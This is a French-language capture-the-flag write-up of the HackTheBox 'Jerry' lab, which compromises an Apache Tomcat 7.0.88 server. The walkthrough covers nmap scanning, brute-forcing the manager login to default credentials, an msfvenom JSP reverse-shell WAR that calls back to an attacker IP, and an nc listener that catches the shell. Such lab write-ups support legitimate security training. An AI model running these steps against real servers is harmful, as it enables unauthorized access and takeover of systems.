---
description: >-
  Jerry HackTheBox Easy Windows machine writeup covering information leakage and abusing Tomcat [Intrusion & privilege escalation], with practical commands, foothold analysis, and privilege escalation notes.
icon: windows
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Jerry HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Jerry" %}

{% hint style="warning" %}
**Skills:**

* Information Leakage
* Abusing Tomcat \[Intrusion & Privilege Escalation]
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (998).png" alt=""><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (999).png" alt=""><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -min-rate 5000 -Pn 10.10.10.95 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1000).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard.

<figure><img src="../../../.gitbook/assets/image (1001).png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p8080 10.10.10.95 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1002).png" alt=""><figcaption></figcaption></figure>

## Port 8080 - Tomcat

Le port 8080 héberge un serveur **Apache Tomcat**. Une analyse avec `whatweb` révèle la version **7.0.88**, connue pour être vulnérable.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (1003).png" alt=""><figcaption></figcaption></figure></div>

<figure><img src="../../../.gitbook/assets/image (1004).png" alt=""><figcaption></figcaption></figure>

### Information Leakage

**Connexion au Panneau d'Administration**

<figure><img src="../../../.gitbook/assets/image (1005).png" alt=""><figcaption></figcaption></figure>

Nous tentons d’accéder au panneau `/manager/html` avec les identifiants par défaut (ex. `admin:admin`), mais cela échoue.

{% embed url="https://github.com/bl4de/security-tools/blob/master/apache-tomcat-login-bruteforce.py" %}

**Attaque de Force Brute sur les Identifiants**

Nous utilisons le dictionnaire `tomcat-betterdefaultpasslist.txt` de SecLists pour effectuer une attaque de force brute sur les identifiants :

Pour automatiser cette tâche, nous utilisons un script Python :

```bash
python3 apache-tomcat-login-bruteforce.py -H 10.10.10.95 -p 8080 -P http
```

**Résultat :** Les identifiants valides trouvés sont :\
`tomcat:s3cret`

<figure><img src="../../../.gitbook/assets/image (1006).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1007).png" alt=""><figcaption></figcaption></figure>

### Vulnerability Tomcat:

**1. Génération d’un Fichier WAR :**\
Nous utilisons `msfvenom` pour créer un fichier WAR contenant un shell inversé :

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.15 LPORT=443 -f war -o reverse.war
```

<figure><img src="../../../.gitbook/assets/image (1008).png" alt=""><figcaption></figcaption></figure>

**2. Déploiement via le Manager Tomcat :**\
Nous téléversons le fichier WAR dans le panneau `/manager/html`.

<figure><img src="../../../.gitbook/assets/image (1009).png" alt="" width="563"><figcaption></figcaption></figure>

**3. Écoute du Shell Inversé :**\
Nous mettons en place un listener pour capturer la connexion inversée :

```bash
rlwrap nc -nlvp 443
```

En exécutant le fichier déployé (`/reverse`), nous obtenons un shell interactif sur la machine cible.

<figure><img src="../../../.gitbook/assets/image (1010).png" alt=""><figcaption></figcaption></figure>

### Flags user.txt + root.txt :)

<figure><img src="../../../.gitbook/assets/image (1011).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1012).png" alt="" width="509"><figcaption></figcaption></figure>
